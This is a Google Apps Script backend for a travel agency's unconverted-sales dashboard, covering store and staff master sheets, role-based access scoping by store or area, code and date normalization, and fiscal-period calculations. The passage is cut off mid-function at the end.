/**
 * ============================================================================
 * Code.gs
 * 「46期未成約リスト」ダッシュボード - バックエンドAPI
 * ----------------------------------------------------------------------------
 * フロントエンド（Index.html / Javascript.html）から google.script.run 経由で
 * 呼び出される全APIをここに定義する。InitSheet.gs で構築したシート構造を前提とする。
 *
 * 店舗・スタッフは「店舗マスタ」「スタッフマスタ」シート（InitSheet.gs が作成）を
 * 正として動的に扱う。「店舗マスタ」シートが存在しない古い環境向けに、下記の
 * DEFAULT_SHOP_LIST を最終フォールバックとして残している。
 * ============================================================================
 */

// ---- フォールバック用の既定10店舗（「店舗マスタ」シートが無い場合のみ使用） --
const DEFAULT_SHOP_LIST = [
  { code: '046', name: '水戸コムボックス310' },
  { code: '051', name: '高崎オーパ' },
  { code: '053', name: 'イオンモール甲府昭和' },
  { code: '054', name: '宇都宮' },
  { code: '081', name: 'ららぽーと沼津' },
  { code: '596', name: 'けやきウォーク前橋' },
  { code: '717', name: 'イーアスつくば' },
  { code: '763', name: 'MIDORI長野' },
  { code: 'B66', name: 'イオンモール太田' },
  { code: 'B79', name: '(旧)イオンモール甲府昭和' }
];

// ---- 店舗別データシート 共通27列ヘッダー（順序はシートの実列と完全一致） --
const HEADERS_MAIN = [
  'リセール',
  'STS',
  '成約PAX',
  '月',
  '対象年月日',
  '営業所コード',
  '社員番号',
  '社員名',
  '未成約理由(大)',
  '都市コード',
  '種別',
  '出発年月',
  '旅行目的(小)',
  '接客方法',
  'HIS利用歴',
  '詳細',
  'ACT日',
  'ACT内容',
  '備考',
  '記録番号',
  '最終アクション日',
  '対応状況',
  '予約番号',
  '次回ACT・進捗★手入力',
  '相談予約No☆自動反映',
  '名前☆自動反映',
  '連絡先☆自動反映'
];

// 画面が読み取らない列。ダッシュボードへ送るデータから除いて通信量を抑える。
// （書き込みは従来どおり行うため、シート上の列構成は変わらない）
const PAYLOAD_SKIP_COLUMNS = {
  '備考': true,
  '記録番号': true,
  '対応状況': true,
  '予約番号': true,
  '相談予約No☆自動反映': true,
  '名前☆自動反映': true,
  '連絡先☆自動反映': true
};

// ---- 各種ドロップダウンマスタ（固定選択肢） -------------------------------
const REASON_MASTER = [
  '料金のみ／旅行・日程検討中',
  '料金が高い',
  '席が取れない',
  'ツアー内容（料金以外）',
  '手数料',
  '代案提示中',
  '方面がまとまっていない',
  'ホテルが取れない',
  'HISオンラインに誘導',
  'インフォーム力が足りなかった',
  'カード利用希望のため',
  '燃油サーチャージ'
];

const TYPE_MASTER = [
  'Ciao',
  'imp',
  'AirZ・DP',
  'PEX',
  'IT',
  '代売',
  'ホテルのみ',
  'ﾋﾞｼﾞﾈｽ以上',
  'ﾉｰﾏﾙ'
];

const PURPOSE_MASTER = [
  'ハネムーン',
  '友人・知人',
  '家族旅行（子・12歳以上）',
  '家族旅行（子・12歳未満）',
  '一人旅',
  '家族旅行（夫婦のみ）',
  '家族旅行（3世代）',
  '挙式',
  '挙式列席者',
  '社員・団体旅行',
  '学生旅行',
  'イベント・その他',
  '家族旅行（その他）'
];

const CONTACT_MASTER = [
  '来店(相談予約)',
  '来店(W/I)',
  '電話',
  'VC',
  'メール'
];

// ---- シート名 --------------------------------------------------------------
const SUMMARY_SHEET_NAME = '店舗別サマリ';
const SHOP_MASTER_SHEET_NAME = '店舗マスタ';
const STAFF_MASTER_SHEET_NAME = 'スタッフマスタ';

/**
 * ① Webアプリとしてアクセスされた際のエントリポイント。
 */
function doGet(e) {
  return HtmlService.createTemplateFromFile('Index')
    .evaluate()
    .setTitle(appTitle_())
    .addMetaTag('viewport', 'width=device-width, initial-scale=1')
    .setXFrameOptionsMode(HtmlService.XFrameOptionsMode.ALLOWALL);
}

/**
 * Index.html から他のHTMLファイル（Javascript.html等）をインクルードするためのヘルパー。
 */
/** 画面・ブラウザのタブに出すタイトル。表示中の期の番号が入る（例：「47期未成約ダッシュボード」） */
function appTitle_() {
  try {
    const periods = getRecentPeriods_();
    return periods[periods.length - 1].periodNumber + '期未成約ダッシュボード';
  } catch (e) {
    return '未成約ダッシュボード';
  }
}

function include(filename) {
  return HtmlService.createHtmlOutputFromFile(filename).getContent();
}

// ============================================================================
// 店舗マスタ / スタッフマスタ 共通ヘルパー
// ============================================================================

/**
 * 「店舗マスタ」シートの全行（有効・無効を問わず）を返す。
 * シートが存在しない場合は null（＝旧環境。呼び出し側は DEFAULT_SHOP_LIST にフォールバックする）。
 */
/** 営業所コードの桁数（HISの営業所コードは「046」「B66」など3桁） */
const OFFICE_CODE_LENGTH = 3;

/**
 * 営業所コードを正規化する。
 * 「046」のような先頭0付きのコードは、スプレッドシートに書き込むと数値46として
 * 保存されてしまい、読み戻したときに「46」になる。そのままではCSVの「046」と
 * 一致せず、店舗の判定にも重複判定にも失敗するため、読み取り時に3桁へ戻す。
 * 英字を含むコード（B66など）や4桁以上のコードはそのまま返す。
 */
function normalizeOfficeCode_(value) {
  const s = String(value === null || value === undefined ? '' : value).trim();
  if (s === '') return '';
  if (/^\d+$/.test(s) && s.length < OFFICE_CODE_LENGTH) {
    return ('0000' + s).slice(-OFFICE_CODE_LENGTH);
  }
  return s;
}

/**
 * 社員番号の桁数。営業日報の社員番号は5桁で、「01234」のように0で始まる人がいる。
 * 桁数が変わった場合はここを直せば全体に反映される。
 */
const EMPLOYEE_NO_LENGTH = 5;

/**
 * 社員番号を正規化する。営業所コードと同じく、スプレッドシートに書き込むと
 * 「01234」が数値1234として保存され、先頭の0が失われる。
 * 同じ人が「01234」と「1234」に分かれてしまわないよう、読み取り時に5桁へ戻す。
 * 英字を含む番号や5桁以上の番号はそのまま返す。
 */
function normalizeEmployeeNo_(value) {
  const s = String(value === null || value === undefined ? '' : value).trim();
  if (s === '') return '';
  if (/^\d+$/.test(s) && s.length < EMPLOYEE_NO_LENGTH) {
    return (new Array(EMPLOYEE_NO_LENGTH + 1).join('0') + s).slice(-EMPLOYEE_NO_LENGTH);
  }
  return s;
}

/**
 * 重複判定に使う値を、表記の揺れを吸収した形にそろえる。
 * スプレッドシートは「046」を数値46として保存するため、CSV側の文字列と
 * そのまま比べると別物になってしまう。数字だけの値は先頭の0を落として比べる。
 * これにより「046」と「46」、「01234」と「1234」が同じものとして扱われる。
 */
/**
 * 対象年月日を比較・判定用の「YYYYMMDD」にそろえる。
 * 保存期間の判定・期の判定・重複判定は文字列の大小で行うため、スプレッドシート上で
 * 日付型になったセル（直接入力すると自動で日付になる）・「2026/8/1」「2026-08-01」形式・
 * 前後の空白などがそのままだと、最近の相談が「2年以上前」と誤判定されて一覧から消え、
 * アーカイブへ移されてしまう。読み取れない値はそのまま返す（消すより見えている方が安全なため）。
 */
function normalizeTargetDate_(value) {
  if (value === null || value === undefined) return '';
  if (Object.prototype.toString.call(value) === '[object Date]') {
    return isNaN(value.getTime()) ? '' : Utilities.formatDate(value, Session.getScriptTimeZone(), 'yyyyMMdd');
  }
  // 全角数字・全角記号（２０２６／０９／０１ など）は半角にそろえてから判定する
  let s = String(value).trim();
  if (typeof s.normalize === 'function') s = s.normalize('NFKC');
  const m = /^(\d{4})[\/\-.](\d{1,2})[\/\-.](\d{1,2})$/.exec(s);
  if (m) return m[1] + ('0' + m[2]).slice(-2) + ('0' + m[3]).slice(-2);
  return s;
}

/** "YYYYMMDD" が実在する日付か（20261340 や abc のような値を弾く。年は2000〜2100のみ） */
function isValidYmd_(s) {
  if (!/^\d{8}$/.test(String(s))) return false;
  const y = parseInt(String(s).substring(0, 4), 10);
  const m = parseInt(String(s).substring(4, 6), 10);
  const d = parseInt(String(s).substring(6, 8), 10);
  if (y < 2000 || y > 2100) return false;
  const dt = new Date(y, m - 1, d);
  return dt.getFullYear() === y && dt.getMonth() === m - 1 && dt.getDate() === d;
}

function canonicalKeyPart_(value) {
  const s = String(value === null || value === undefined ? '' : value).trim();
  if (/^\d+$/.test(s)) return String(parseInt(s, 10));
  return s;
}

/**
 * 社員を一意に識別するキー。社員番号の桁落ちがあっても同一人物とみなす。
 * これを使わないと、同じ人が個人別サマリで2人に分かれたり、
 * スタッフマスタへ重複して自動登録されたりする。
 */
function employeeKey_(empNo, empName) {
  // 「山田 太郎」「山田　太郎」「山田太郎」のような空白・全角半角の違いは、同じ人として扱う
  return canonicalKeyPart_(empNo) + '_' + normalizeForMatch_(empName);
}

/**
 * 「店舗マスタ」シートに4列目「エリア名」が無い旧環境向けに、列を補う。
 * 多店舗展開（60店舗規模）に伴い、店舗を束ねる「エリア」区分をCSVから取り込んで
 * 絞り込みに使えるようにするため、店舗単位の属性として店舗マスタに持たせている。
 * 既存の店番・店舗名・有効列はそのまま、4列目が空欄のときだけ見出しを補う。
 * 読み取り処理（全ユーザーの画面表示のたびに走る）からは呼ばない。エリア名を書き込む
 * 処理の直前にだけ呼ぶことで、閲覧のたびにシートへ書き込みが発生しないようにしている。
 */
function ensureShopMasterAreaColumn_(sheet) {
  if (sheet.getMaxColumns() < 4) {
    sheet.insertColumnsAfter(sheet.getMaxColumns(), 4 - sheet.getMaxColumns());
  }
  const headerCell = sheet.getRange(1, 4);
  if (String(headerCell.getValue() || '').trim() === '') {
    headerCell.setValue('エリア名')
      .setFontWeight('bold').setBackground('#1c4587').setFontColor('#ffffff').setHorizontalAlignment('center');
    sheet.setColumnWidth(4, 140);
  }
}

function getAllShopMasterRows_() {
  const ss = SpreadsheetApp.getActiveSpreadsheet();
  const sheet = ss.getSheetByName(SHOP_MASTER_SHEET_NAME);
  if (!sheet) return null;

  const lastRow = sheet.getLastRow();
  if (lastRow < 2) return [];

  // エリア名（4列目）が無い旧環境でも読めるよう、実在する列数までだけ読む（ここでは書き込まない）
  const readCols = Math.min(4, sheet.getMaxColumns());
  const values = sheet.getRange(2, 1, lastRow - 1, readCols).getValues();
  const list = [];
  values.forEach(function (row, i) {
    const code = normalizeOfficeCode_(row[0]);
    const name = String(row[1] || '').trim();
    if (!code && !name) return;
    const area = readCols >= 4 ? String(row[3] === null || row[3] === undefined ? '' : row[3]).trim() : '';
    list.push({ rowIndex: i + 2, code: code, name: name, active: row[2] !== false, area: area });
  });
  return list;
}

/** 店舗マスタの指定行にエリア名を書き込む（4列目が無い旧環境では先に列を補う） */
function setShopMasterArea_(masterSheet, rowIndex, area) {
  ensureShopMasterAreaColumn_(masterSheet);
  masterSheet.getRange(rowIndex, 4).setValue(safeCell_(area));
}

/**
 * 現在有効な店舗一覧（{code, name}の配列）を返す。ダッシュボードデータ取得・
 * 新規登録・CSVインポート等、アプリ全体から店舗を横断参照する処理はすべてこれを使う。
 */
/**
 * CSVの「営業所名」を店舗名として使える形にそろえる。
 * 営業日報の営業所名は「イーアスつくば 営業所」「水戸コムボックス310営業所」のように
 * 末尾に「営業所」が付き、間の空白も揺れる。既存の店舗名と一致させるため、
 * 空白を詰めて末尾の「営業所」を取り除く。
 * @return {string} 店舗名（使えない場合は空文字）
 */
function shopNameFromCsv_(value) {
  let s = String(value === null || value === undefined ? '' : value).trim();
  if (s === '') return '';
  s = s.replace(/[\u3000\s]+/g, ' ').trim();   // 全角空白も半角1つに
  s = s.replace(/[\s]*営業所$/, '').trim();      // 末尾の「営業所」を除く
  s = s.replace(/[\s]+/g, '');                  // 店舗名の途中の空白は詰める
  return s;
}

/** 仮登録の店舗名（「未設定(046)」など）かどうか */
function isPlaceholderShopName_(name) {
  return /^未設定\(.*\)$/.test(String(name || '').trim());
}

function getShopList_() {
  const rows = getAllShopMasterRows_();
  if (rows === null) return DEFAULT_SHOP_LIST.slice(); // 「店舗マスタ」未作成の旧環境向けフォールバック

  // 同じ店番の行が複数ある場合は1件にまとめる。
  // 過去に店番の桁落ちで「未設定(046)」が重複登録された環境があり、
  // 後の行を採用すると正式名称の店舗が仮登録側に上書きされてしまうため、
  // 正式名称のほうを必ず優先する。
  const byCode = {};
  const order = [];
  rows.filter(function (s) { return s.active; }).forEach(function (s) {
    const current = byCode[s.code];
    if (!current) {
      byCode[s.code] = s;
      order.push(s.code);
      return;
    }
    if (isPlaceholderShopName_(current.name) && !isPlaceholderShopName_(s.name)) {
      byCode[s.code] = s; // 仮登録より正式名称を優先
    }
  });
  return order.map(function (code) {
    return { code: byCode[code].code, name: byCode[code].name, area: byCode[code].area || '' };
  });
}

// ---- 本部（店舗に属さないスタッフ）用の擬似所属 -----------------------------
// 本部の社員は営業日報のCSVに出てこないため、店舗マスタにも実績データにも現れない。
// 店舗マスタには登録せず（データシートも作られない）、スタッフマスタの
// 「営業所コード」にこの値を入れることで、どの店舗にも属さない扱いにする。
// 自店舗しか見られない「一般」権限では見るものが無くなるため、本部は
// 「管理者」「マスタ管理」のみ設定できる。
const HQ_OFFICE_CODE = 'HQ';
const HQ_OFFICE_NAME = '本部';

function isHqOfficeCode_(code) {
  return String(code === null || code === undefined ? '' : code).trim().toUpperCase() === HQ_OFFICE_CODE;
}

/** 営業所コードに対応する表示名を返す（本部・未登録コードも扱えるようにする） */
function officeNameForCode_(code, shopNameByCode) {
  if (isHqOfficeCode_(code)) return HQ_OFFICE_NAME;
  return (shopNameByCode && shopNameByCode[code]) || code;
}

// ---- 権限レベル（スタッフマスタ「権限レベル」列に格納する文字列） -----------
//   一般　　　＝自店舗のみ閲覧・入力
//   管理者　　＝自エリア（所属店舗と同じエリアの全店舗）のみ閲覧・入力
//   AL　　　　＝全エリアを閲覧・入力（CSV取込・マスタ編集は不可）
//   マスタ管理＝すべての権限（全エリア閲覧・入力＋CSV取込＋店舗/スタッフマスタの編集・追加など）
const ROLE_GENERAL = '一般';
const ROLE_MANAGER = '管理者';
const ROLE_AL = 'AL';
const ROLE_MASTER = 'マスタ管理';

/**
 * 「スタッフマスタ」シートの全行を返す。
 * 列構成: 営業所コード / 社員番号 / 社員名 / Googleアカウント / 権限レベル / 有効
 */
function getStaffMasterRows_() {
  const ss = SpreadsheetApp.getActiveSpreadsheet();
  const sheet = ss.getSheetByName(STAFF_MASTER_SHEET_NAME);
  if (!sheet) return [];

  const lastRow = sheet.getLastRow();
  if (lastRow < 2) return [];

  const values = sheet.getRange(2, 1, lastRow - 1, 6).getValues();
  const list = [];
  values.forEach(function (row, i) {
    const officeCode = normalizeOfficeCode_(row[0]);
    const empNo = normalizeEmployeeNo_(row[1]);
    const empName = String(row[2] || '').trim();
    const googleAccount = String(row[3] || '').trim();
    const role = normalizeRole_(row[4]);
    if (!empName && (empNo === '' || empNo === null)) return;
    list.push({
      rowIndex: i + 2,
      officeCode: officeCode,
      employeeNo: empNo,
      employeeName: empName,
      googleAccount: googleAccount,
      role: role,
      active: row[5] !== false
    });
  });
  return list;
}

/**
 * スタッフマスタ「権限レベル」列の値を、既知の4値（一般／管理者／AL／マスタ管理）に正規化する。
 * 空欄・不明な値は「一般」として扱う（安全側）。旧バージョンのTRUE/FALSE（管理者権限チェックボックス）が
 * 残っている場合は、後方互換のためTRUE→AL（全エリア閲覧）として読み替える。
 */
function normalizeRole_(rawValue) {
  const v = String(rawValue === undefined || rawValue === null ? '' : rawValue).trim();
  // 全角・半角や大文字小文字の違い（「ＡＬ」「al」など）は同じ値として扱う
  const k = (typeof v.normalize === 'function' ? v.normalize('NFKC') : v).replace(/\s+/g, '').toUpperCase();
  if (v === ROLE_MASTER || k === 'マスタ') return ROLE_MASTER;
  if (k === 'AL') return ROLE_AL;
  if (v === ROLE_MANAGER) return ROLE_MANAGER;
  // 旧仕様（管理者権限チェックボックス）のTRUEは、当時「全店舗を閲覧できる管理者」だったため、
  // 同じ範囲を見られるALへ読み替える（新しい「管理者」は自エリアのみ）
  if (k === 'TRUE') return ROLE_AL;
  return ROLE_GENERAL;
}

/**
 * ログイン中ユーザーの権限コンテキストを解決する。
 * Session.getActiveUser().getEmail() で取得したメールアドレスを「スタッフマスタ」の
 * Googleアカウント列と照合し、一致すればその人の権限レベル・所属店舗を返す。
 * ・マスタ管理　　　　＝ 全店舗閲覧＋CSVインポート＋店舗/スタッフマスタの編集・追加
 * ・管理者（所長・チーフ）＝ 全店舗閲覧のみ（CSV・マスタ編集は不可）
 * ・一般　　　　　　　＝ officeCode で自店舗のデータのみに絞り込む
 * ・メール取得不可、またはスタッフマスタに未登録（Googleアカウント欄が空欄・無効化済み）の場合：
 *   - 「マスタ管理」がGoogleアカウント付きで1人も登録されていない導入初期は、締め出しを
 *     避けるため従来どおりマスタ管理相当とする。
 *   - マスタ管理が1人でも登録された後は「管理者」相当（全店舗の閲覧・入力は可、全データ削除・
 *     CSV取込・店舗/スタッフ編集・アーカイブは不可）とする。全社展開後は大多数の社員が未登録の
 *     ため、誰か1人の誤操作で全社のデータが消える事態を防ぐ。
 */
function getCurrentUserContext_() {
  let email = '';
  try {
    email = Session.getActiveUser().getEmail() || '';
  } catch (e) {
    email = '';
  }

  const staff = getStaffMasterRows_();
  const resolved = resolveRoleForEmail_(email, staff, getSpreadsheetOwnerEmail_());
  const matched = resolved.matched;
  const shopList = getShopList_();
  const shopByCode = {};
  shopList.forEach(function (s) { shopByCode[s.code] = s; });

  let role = resolved.role;
  let officeCode = null, officeName = null, employeeName = null, identified = false;
  if (matched) {
    const shop = shopByCode[matched.officeCode];
    officeCode = matched.officeCode;
    officeName = isHqOfficeCode_(matched.officeCode)
      ? HQ_OFFICE_NAME
      : (shop ? shop.name : matched.officeCode);
    employeeName = matched.employeeName;
    identified = true;
  }

  // 閲覧・入力できる範囲（scope）：all＝全エリア／area＝自エリアのみ／store＝自店舗のみ
  let scope = 'store', areaName = '', areaMissing = false;
  if (role === ROLE_MASTER || role === ROLE_AL) {
    scope = 'all';
  } else if (role === ROLE_MANAGER) {
    if (isHqOfficeCode_(officeCode)) {
      // 本部所属の「管理者」は担当エリアを持たず、自エリアのデータが無い。旧仕様では全店舗を
      // 見られたため、画面が空になってしまわないようALと同じ扱いにする。
      role = ROLE_AL;
      scope = 'all';
    } else {
      const own = shopByCode[officeCode];
      areaName = own && own.area ? own.area : '';
      if (areaName) {
        scope = 'area';
      } else {
        // 所属店舗にエリアが未設定なら、範囲を広げず自店舗のみにとどめる（安全側）
        scope = 'store';
        areaMissing = true;
      }
    }
  }

  let scopeLabel;
  if (scope === 'all') scopeLabel = '全エリア';
  else if (scope === 'area') scopeLabel = 'エリア「' + areaName + '」のみ';
  else scopeLabel = '自店舗のみ' + (areaMissing ? '（所属店舗のエリアが未設定のため）' : '');

  return {
    email: email,
    identified: identified,
    role: role,
    officeCode: officeCode,
    officeName: officeName,
    employeeName: employeeName,
    hasMaster: hasRegisteredMaster_(staff),
    isOwner: resolved.isOwner === true,
    scope: scope,
    areaName: areaName,
    areaMissing: areaMissing,
    scopeLabel: scopeLabel,
    canViewAllStores: scope === 'all',
    // CSV取込・スタッフ編集は、マスタ管理のほか、スタッフマスタに登録済みのAL・管理者もできる。
    // スタッフマスタに登録が無い人（未登録のためALと同じ扱いになっている人）は、閲覧・入力だけで、これらはできない。
    canImportCsv: role === ROLE_MASTER || (!!matched && (role === ROLE_AL || role === ROLE_MANAGER)),
    canEditStaff: role === ROLE_MASTER || (!!matched && (role === ROLE_AL || role === ROLE_MANAGER)),
    canManageMaster: role === ROLE_MASTER
  };
}

/**
 * 店舗が、現在のユーザーの閲覧・入力できる範囲に入っているか。
 * 範囲が決まらない（自店舗のみなのに所属店舗が不明、など）場合は、何も見せない（安全側）。
 */
function isShopInScope_(ctx, shop) {
  if (!shop) return false;
  if (ctx.scope === 'all') return true;
  if (ctx.scope === 'area') return !!ctx.areaName && shop.area === ctx.areaName;
  return !!ctx.officeCode && shop.code === ctx.officeCode;
}

function filterShopsByScope_(shopList, ctx) {
  return shopList.filter(function (s) { return isShopInScope_(ctx, s); });
}

/** 営業所コードが範囲に入っているか（本部・未登録の営業所は、全エリアを見られる人だけに見える） */
function isOfficeInScope_(ctx, officeCode, shopByCode) {
  if (ctx.scope === 'all') return true;
  return isShopInScope_(ctx, shopByCode[officeCode]);
}

/**
 * 「管理者」は所属店舗のエリアの全店舗を見られる権限。所属店舗にエリアが未設定だと
 * 範囲を決められず自店舗のみの表示になるため、登録時にその旨を知らせる。
 */
function managerAreaWarning_(role, officeCode) {
  if (role !== ROLE_MANAGER || isHqOfficeCode_(officeCode)) return '';
  const shop = getShopList_().filter(function (s) { return s.code === officeCode; })[0];
  if (shop && shop.area) return '';
  return '所属店舗にエリアが未設定のため、この方は当面「自店舗のみ」の表示になります。' +
    'エリアは営業日報CSVの取り込み、または「店舗管理」の編集で設定できます。';
}

// スタッフも行番号で指定して操作するため、画面を開いた後に一覧の並びが変わると
// 別の人を編集・削除してしまう。操作のたびに社員番号＋社員名が一致するか確かめる。
const STAFF_ROW_MOVED_MESSAGE =
  'スタッフ一覧を開いた後に、一覧の並びや内容が変わっています（他の方の追加・削除・重複整理など）。' +
  '別のスタッフを変更しないよう処理を中止しました。画面を再読み込みしてから、もう一度操作してください。';

function assertStaffRowIdentity_(staffRow, expected) {
  if (!staffRow || !expected || typeof expected !== 'object' ||
      employeeKey_(staffRow.employeeNo, staffRow.employeeName) !== employeeKey_(expected.employeeNo, expected.employeeName)) {
    throw new Error(STAFF_ROW_MOVED_MESSAGE);
  }
}

/**
 * メールアドレスとスタッフ一覧から権限を決める（ログイン時と、スタッフ編集時の
 * 「自分を締め出さないか」の確認で、必ず同じ規則を使うための唯一の判定関数）。
 * ・有効なスタッフのGoogleアカウントと一致 → その人の権限
 * ・一致しない（未登録・無効化・メール取得不可）→ マスタ管理が1人も登録されていない導入初期は
 *   締め出し防止のためマスタ管理、それ以降はAL相当（全エリアの閲覧・入力のみ）
 */
function resolveRoleForEmail_(email, staffRows, ownerEmail) {
  const emailLower = String(email || '').trim().toLowerCase();
  const matched = emailLower ? ((staffRows || []).find(function (s) {
    return s.active && s.googleAccount && String(s.googleAccount).trim().toLowerCase() === emailLower;
  }) || null) : null;
  // このスプレッドシートの所有者は、スタッフマスタの登録内容に関係なく常にマスタ管理。
  // 所有者はシートを直接編集できる立場なので新しい権限を与えることにはならず、登録アドレスの
  // 誤りなどで所有者自身が管理画面に入れなくなる事故（締め出し）を防ぐ。
  const isOwner = !!emailLower && !!ownerEmail && emailLower === String(ownerEmail).trim().toLowerCase();
  if (isOwner) return { matched: matched, role: ROLE_MASTER, isOwner: true };
  if (matched) return { matched: matched, role: matched.role, isOwner: false };
  return { matched: null, role: hasRegisteredMaster_(staffRows) ? ROLE_AL : ROLE_MASTER, isOwner: false };
}

/** このスプレッドシートの所有者のメールアドレス（小文字）。共有ドライブ上などで取得できなければ空文字。 */
function getSpreadsheetOwnerEmail_() {
  try {
    const owner = SpreadsheetApp.getActiveSpreadsheet().getOwner();
    return owner ? String(owner.getEmail() || '').trim().toLowerCase() : '';
  } catch (e) {
    return '';
  }
}

/** Googleアカウント付きで有効な「マスタ管理」が1人以上登録されているか */
function hasRegisteredMaster_(staffRows) {
  return (staffRows || []).some(function (s) {
    return s.active && s.role === ROLE_MASTER && !!s.googleAccount;
  });
}

/**
 * スタッフマスタの変更によって、操作している本人がマスタ管理でなくなってしまう
 * （＝管理タブが開けなくなり、自分では元に戻せなくなる）操作を止める。
 * 判定はログイン時と同じ resolveRoleForEmail_ で「変更後の一覧」に対して行う。
 * @param {Array} afterRows 変更を反映した後のスタッフ一覧（getStaffMasterRows_と同じ形）
 */
function assertNotLockingSelfOut_(afterRows) {
  let email = '';
  try { email = String(Session.getActiveUser().getEmail() || '').trim().toLowerCase(); } catch (e) { email = ''; }
  if (resolveRoleForEmail_(email, afterRows, getSpreadsheetOwnerEmail_()).role !== ROLE_MASTER) {
    throw new Error(
      'この変更を保存すると、操作しているあなた（' + (email || 'Googleアカウントを確認できません') + '）が' +
      '「マスタ管理」でなくなり、この管理画面を使えなくなります（ご自身では元に戻せません）。\n' +
      '先にご自身をGoogleアカウント付きの「マスタ管理」として登録してから、もう一度操作してください。');
  }
}

/**
 * フロントエンドから呼び出す、ログイン中ユーザーの権限コンテキスト取得API。
 */
function getCurrentUserContext() {
  try {
    return { success: true, context: getCurrentUserContext_() };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

/**
 * ② フロントエンドの各種セレクトボックス／フォームで使用するマスタデータ一式を返す。
 */
function getMetaMasters() {
  try {
    const ctx = getCurrentUserContext_();
    const allShops = getShopList_();
    const allShopByCode = {};
    allShops.forEach(function (s) { allShopByCode[s.code] = s; });
    const shopList = filterShopsByScope_(allShops, ctx);
    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const employeeMap = {};

    // スタッフマスタに登録済みの社員（まだ実績が無いスタッフも含む）を先に反映
    // （閲覧できる範囲（自店舗／自エリア／全エリア）のスタッフだけに絞り込む）
    getStaffMasterRows_().forEach(function (s) {
      if (!s.active) return;
      if (!isOfficeInScope_(ctx, s.officeCode, allShopByCode)) return;
      const key = String(s.employeeNo) + '_' + String(s.employeeName);
      employeeMap[key] = { employeeNo: s.employeeNo, employeeName: s.employeeName, officeCode: s.officeCode };
    });

    // 各店舗の実績データから、マスタ未登録の社員も自動的に拾い上げる
    shopList.forEach(function (shop) {
      const sheet = ss.getSheetByName(shop.name);
      if (!sheet) return;

      const lastRow = sheet.getLastRow();
      if (lastRow < 2) return;

      const values = sheet.getRange(2, 1, lastRow - 1, HEADERS_MAIN.length).getValues();
      values.forEach(function (row) {
        const empNo = row[6];  // 社員番号（7列目）
        const empName = row[7]; // 社員名（8列目）
        if ((empNo === '' || empNo === null) && (empName === '' || empName === null)) return;

        // 桁落ちした社員番号でも同一人物としてまとめる
        const key = employeeKey_(empNo, empName);
        if (!employeeMap[key]) {
          employeeMap[key] = {
            employeeNo: normalizeEmployeeNo_(empNo),
            employeeName: empName,
            officeCode: row[5] // 営業所コード（6列目）
          };
        }
      });
    });

    const areaList = shopList
      .map(function (s) { return s.area; })
      .filter(function (a, i, arr) { return a && arr.indexOf(a) === i; })
      .sort(function (a, b) { return String(a).localeCompare(String(b), 'ja'); });

    return {
      success: true,
      shopList: shopList.map(function (s) { return s.name; }),
      // 店舗名→エリア名（画面で、選んだエリアに合わせて店舗の選択肢を絞り込むために使う）
      shopAreaMap: shopList.reduce(function (m, s) { m[s.name] = s.area || ''; return m; }, {}),
      areaList: areaList,
      reasonMaster: REASON_MASTER.slice(),
      typeMaster: TYPE_MASTER.slice(),
      purposeMaster: PURPOSE_MASTER.slice(),
      contactMaster: CONTACT_MASTER.slice(),
      employeeList: Object.keys(employeeMap).map(function (k) { return employeeMap[k]; }),
      userContext: ctx
    };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

// ============================================================================
// 会計期ヘルパー（46期は2025年11月始まり・10月終わり。以降は1期ずつスライド）
// ============================================================================
const FISCAL_BASE_PERIOD = 46;
const FISCAL_BASE_START_CAL_YEAR = 2025; // 46期の開始暦年（2025年11月に開始）
// 画面に表示する範囲（＝保存期間。これより前のデータは履歴アーカイブへ退避される）
//   'FISCAL_YEAR_AND_PREVIOUS' … 当期＋前期（11月始まりの2年分）。画面は標準で当期を表示し、「表示する期」で前期へ切り替えて
//                                見る・入力できる。前々期より前は履歴アーカイブへ退避される
//   'FISCAL_YEAR'   … 当期のみ（11月始まりの1年。上期＝11〜4月の間は上期だけ、下期＝5〜10月は上期＋下期）
//   'RECENT_HALVES' … 直近 RETENTION_PERIOD_COUNT 半期（4なら過去2年）
const RETENTION_MODE = 'FISCAL_YEAR_AND_PREVIOUS';
const RETENTION_PERIOD_COUNT = 4;        // RETENTION_MODE が 'RECENT_HALVES' のときの半期数（4＝過去2年）

/**
 * "YYYYMMDD" 形式の対象年月日から、その日付が属する会計期・上期/下期を算出する。
 * @return {{periodNumber:number, half:'first_half'|'second_half'}|null}
 */
function getFiscalPeriodInfo_(yyyymmdd) {
  const s = String(yyyymmdd || '');
  if (s.length < 6) return null;
  const y = parseInt(s.substring(0, 4), 10);
  const m = parseInt(s.substring(4, 6), 10);
  if (!y || !m) return null;
  const fiscalStartCalYear = (m >= 11) ? y : y - 1;
  const periodNumber = FISCAL_BASE_PERIOD + (fiscalStartCalYear - FISCAL_BASE_START_CAL_YEAR);
  const half = (m >= 11 || m <= 4) ? 'first_half' : 'second_half';
  return { periodNumber: periodNumber, half: half };
}

function periodKey_(periodNumber, half) {
  return periodNumber + '_' + half;
}
function periodLabel_(periodNumber, half) {
  return periodNumber + '期' + (half === 'first_half' ? '上期' : '下期');
}

/**
 * 指定日時点（省略時は現在時刻）を基準に、画面に表示する期（RETENTION_MODE 参照。標準は当期のみ）を
 * 古い順に並べて返す。個人別サマリのタブ一覧・データ保存期間の
 * 両方で同じ範囲の定義を共有するための唯一の基準関数。
 */
function getRecentPeriods_(referenceDate) {
  const now = referenceDate || new Date();
  const y = now.getFullYear();
  const m = now.getMonth() + 1;
  let p = FISCAL_BASE_PERIOD + (((m >= 11) ? y : y - 1) - FISCAL_BASE_START_CAL_YEAR);
  let h = (m >= 11 || m <= 4) ? 'first_half' : 'second_half';

  // 当期のみの場合：上期（11〜4月）なら上期の1つ、下期（5〜10月）なら上期と下期の2つ
  const currentFyHalves = (h === 'first_half' ? 1 : 2);
  const count = RETENTION_MODE === 'FISCAL_YEAR' ? currentFyHalves
    : RETENTION_MODE === 'FISCAL_YEAR_AND_PREVIOUS' ? currentFyHalves + 2
    : RETENTION_PERIOD_COUNT;
  const seq = [];
  for (let i = 0; i < count; i++) {
    seq.push({ periodNumber: p, half: h, key: periodKey_(p, h), label: periodLabel_(p, h) });
    if (h === 'second_half') { h = 'first_half'; } else { h = 'second_half'; p = p - 1; }
  }
  seq.reverse(); // 古い→新しい順
  return seq;
}

/**
 * フロントエンドから呼び出す、個人別サマリのタブに表示する直近2年分の期一覧API。
 */
function getAvailablePeriods(fyNumber) {
  try {
    const term = resolveFiscalTerm_(fyNumber);
    const periods = getRecentPeriods_().filter(function (p) { return p.periodNumber === term.periodNumber; });
    return {
      success: true,
